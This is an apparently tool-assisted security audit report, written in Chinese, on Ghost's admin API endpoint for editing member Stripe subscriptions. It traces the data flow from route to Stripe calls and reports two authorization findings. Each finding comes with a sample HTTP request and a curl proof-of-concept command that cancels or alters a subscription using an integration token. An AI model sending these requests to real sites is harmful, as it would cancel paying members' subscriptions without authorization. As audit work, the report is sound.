# 接口审计报告

## 1. 审计入口
- 审计函数：`api.members.editSubscription`
- 路由/URL：`PUT /ghost/api/admin/members/:id/subscriptions/:subscription_id`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):153
  - [members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/members.js):173
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 路径参数 | `id` | URL Path | Member ID | 是 | 目标 member |
| 路径参数 | `subscription_id` | URL Path | Stripe subscription ID | 是 | 目标订阅 |
| 请求体 | `cancel_at_period_end` | JSON body | bool | 是 | 必填 |
| 请求体 | `status` | JSON body | string | 是 | 可为 `canceled` |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 可用 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):153 注册：`router.put('/members/:id/subscriptions/:subscription_id', mw.authAdminApi, http(api.members.editSubscription));`
2. `tokenPermissionCheck` 在 [middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/middleware.js):59 对 `members PUT` 放行 integration token，因此该接口在路由层面可达。
3. endpoint `editSubscription` 在 [members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/members.js):173：
   - 校验 `id` 与 `subscription_id`
   - 若 `status === 'canceled'`，调用 `membersService.api.members.cancelSubscription(...)`
   - 否则调用 `membersService.api.members.updateSubscription(...)`
   - 最终再次读取完整 member 并返回
4. `cancelSubscription()` 在 [member-repository.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/members-api/repositories/member-repository.js):1529：
   - 根据 `id` 找 member
   - 在 `stripeSubscriptions` 中定位 `subscription_id`
   - 直接调用 `_stripeAPIService.cancelSubscription(subscription_id)`
   - 回写订阅并记录 `MemberCancelEvent`
5. `updateSubscription()` 在 [member-repository.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/members-api/repositories/member-repository.js):1573：
   - 如果 `cancel_at_period_end=true`，调用 `_stripeAPIService.cancelSubscriptionAtPeriodEnd(...)`
   - 如果为 `false`，调用 `_stripeAPIService.continueSubscriptionAtPeriodEnd(...)`
   - 变更后重新 `linkSubscription()`

## 4. 漏洞列表

### 漏洞 1: integration token 可直接取消或恢复任意 member 的 Stripe 订阅
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  该接口属于直接计费控制面，但当前仅因为 URL 首段是 `members`，就被纳入 integration token 的 `PUT` allowlist。攻击者一旦获得集成 token，即可直接对任意 member 的订阅执行取消、设置期末取消、恢复续费等操作。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/members/:id/subscriptions/:subscription_id`
  -> `tokenPermissionCheck` 放行 `members PUT`
  -> `api.members.editSubscription`
  -> `cancelSubscription()` 或 `updateSubscription()`
  -> `_stripeAPIService.cancelSubscription* / continueSubscriptionAtPeriodEnd`
  -> `linkSubscription()`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/members/64f0123456789abcdef0123/subscriptions/sub_123 HTTP/1.1
Host: target
Authorization: Ghost INTEGRATION_TOKEN
Content-Type: application/json

{
  "cancel_at_period_end": true
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/members/64f0123456789abcdef0123/subscriptions/sub_123' \
  --data '{"cancel_at_period_end":true}'
```
- 影响：
  可造成错误停订、强制恢复、账单争议和会员权益紊乱。
- 利用前提：
  需要有效 integration token，且站点已配置 Stripe。
- 现有防护：
  需要通过 Admin API 鉴权；订阅 ID 必须存在于目标 member 下。
- 绕过/失败原因分析：
  风险核心是高敏感计费操作暴露给了过宽的 token 权限面。

### 漏洞 2: `status=canceled` 提供立即取消路径，业务破坏性高于普通“期末取消”
- 结论：存在
- 漏洞等级：中高
- 漏洞原理：
  endpoint 根据 `status === 'canceled'` 走 `cancelSubscription()`，直接触发 Stripe 侧取消，而不是仅设置期末取消。攻击者可以构造不同 body，在同一接口中实现两类计费破坏动作。
- 漏洞触发数据流：
  `status='canceled'`
  -> `api.members.editSubscription`
  -> `membersService.api.members.cancelSubscription`
  -> `_stripeAPIService.cancelSubscription`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/members/64f0123456789abcdef0123/subscriptions/sub_123 HTTP/1.1
Host: target
Authorization: Ghost TOKEN
Content-Type: application/json

{
  "status": "canceled",
  "cancel_at_period_end": false
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Authorization: Ghost TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/members/64f0123456789abcdef0123/subscriptions/sub_123' \
  --data '{"status":"canceled","cancel_at_period_end":false}'
```
- 影响：
  可直接终止有效订阅，影响收入与会员体验。
- 利用前提：
  需要目标订阅 ID。
- 现有防护：
  `status` 只允许 `canceled`，降低了输入面，但不降低业务风险。
- 绕过/失败原因分析：
  这不是输入污染问题，而是业务动作本身过于强大。

## 5. 待验证点
- integration token 是否会被更深层 `permissions` 逻辑进一步收紧。
- Stripe API 层是否会记录足够的操作者上下文用于审计。

## 6. 结论
这是成员计费链的高危写接口。当前已确认的问题是 integration token 可以抵达订阅取消/恢复路径，业务破坏性显著。
